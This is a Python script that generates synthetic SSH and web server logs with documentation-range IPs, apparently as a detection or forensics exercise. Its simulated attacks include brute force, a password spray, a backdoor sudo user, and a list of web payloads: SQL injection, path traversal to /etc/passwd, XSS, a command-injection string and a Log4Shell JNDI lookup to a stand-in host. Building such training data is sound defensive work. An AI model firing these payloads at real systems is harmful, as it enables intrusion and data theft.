"""Örnek logları üretir. Tüm IP'ler RFC 5737 belgeleme adresidir, veriler yapaydır."""

import random
from datetime import UTC, datetime, timedelta
from pathlib import Path

HERE = Path(__file__).parent
rng = random.Random(7)  # noqa: S311 - güvenlik amaçlı değil, tekrar üretilebilirlik için
DAY = datetime(2026, 3, 14, tzinfo=UTC)
auth: list[tuple[datetime, str]] = []
web: list[tuple[datetime, str]] = []


def ssh(at: datetime, message: str, proc: str = "sshd") -> None:
    line = f"{at:%b %d %H:%M:%S} web01 {proc}[{rng.randint(1000, 9999)}]: {message}"
    auth.append((at, line))


def http(at: datetime, ip: str, target: str, status: int, agent: str = "Mozilla/5.0") -> None:
    size = rng.randint(200, 9000)
    stamp = f"{at:%d/%b/%Y:%H:%M:%S} +0000"
    web.append((at, f'{ip} - - [{stamp}] "GET {target} HTTP/1.1" {status} {size} "-" "{agent}"'))


# Normal kullanım
for hour in range(8, 19):
    at = DAY + timedelta(hours=hour, minutes=rng.randint(0, 59))
    ssh(at, "Accepted publickey for deploy from 192.0.2.10 port 50122 ssh2: ED25519 SHA256:ornek")
    for _ in range(12):
        moment = DAY + timedelta(hours=hour, seconds=rng.randint(0, 3599))
        page = rng.choice(["/", "/urunler?id=5&sayfa=2", "/ara?q=union+select+shoes", "/iletisim"])
        http(moment, f"192.0.2.{rng.randint(20, 60)}", page, 200)
# Şifresini bir kez yanlış yazan gerçek kullanıcı
at = DAY + timedelta(hours=9, minutes=5)
ssh(at, "Failed password for ayse from 192.0.2.33 port 40100 ssh2")
ssh(at + timedelta(seconds=8), "Accepted password for ayse from 192.0.2.33 port 40100 ssh2")

# 1. saldırgan: web keşfi, SSH kaba kuvvet, giriş, kalıcılık
attacker, at = "203.0.113.66", DAY + timedelta(hours=2, minutes=10)
for index in range(40):
    http(at + timedelta(seconds=index), attacker, f"/yedek{index}.zip", 404, "gobuster/3.6")
at = DAY + timedelta(hours=2, minutes=30)
for index in range(64):
    user = rng.choice(["root", "admin"])
    ssh(at + timedelta(seconds=index * 4), f"Failed password for {user} from {attacker} "
        f"port {41000 + index} ssh2")  # fmt: skip
at += timedelta(seconds=260)
ssh(at, f"Accepted password for admin from {attacker} port 41099 ssh2")
ssh(at + timedelta(minutes=3), "new user: name=destek, UID=1002, GID=1002, home=/home/destek, "
    "shell=/bin/bash, from=/dev/pts/1", "useradd")  # fmt: skip
ssh(at + timedelta(minutes=4), "add 'destek' to group 'sudo'", "usermod")

# 2. saldırgan: parola spreyi
at = DAY + timedelta(hours=13, minutes=20)
for index, user in enumerate(["test", "oracle", "postgres", "git", "ubuntu", "jenkins", "ftp"]):
    ssh(at + timedelta(seconds=index * 15), f"Failed password for invalid user {user} from "
        f"198.51.100.23 port {52000 + index} ssh2")  # fmt: skip

# 3. saldırgan: web istismar denemeleri
at, ip = DAY + timedelta(hours=16), "198.51.100.77"
payloads = [
    ("/urunler?id=1%27%20OR%20%271%27=%271", 200, "sqlmap/1.8"),
    ("/urunler?id=1+UNION+SELECT+user,pass+FROM+users--", 500, "sqlmap/1.8"),
    ("/indir?dosya=..%252f..%252f..%252fetc%252fpasswd", 403, "Mozilla/5.0"),
    ("/ara?q=%3Cscript%3Ealert(1)%3C/script%3E", 200, "Mozilla/5.0"),
    ("/ping?host=127.0.0.1;cat%20/etc/hosts", 400, "Mozilla/5.0"),
    ("/", 200, "${jndi:ldap://203.0.113.9/a}"),
]
for index, (target, status, agent) in enumerate(payloads):
    http(at + timedelta(seconds=index * 20), ip, target, status, agent)

for name, rows in (("auth.log", auth), ("access.log", web)):
    rows.sort(key=lambda row: row[0])
    (HERE / name).write_text("".join(line + "\n" for _, line in rows), encoding="utf-8")
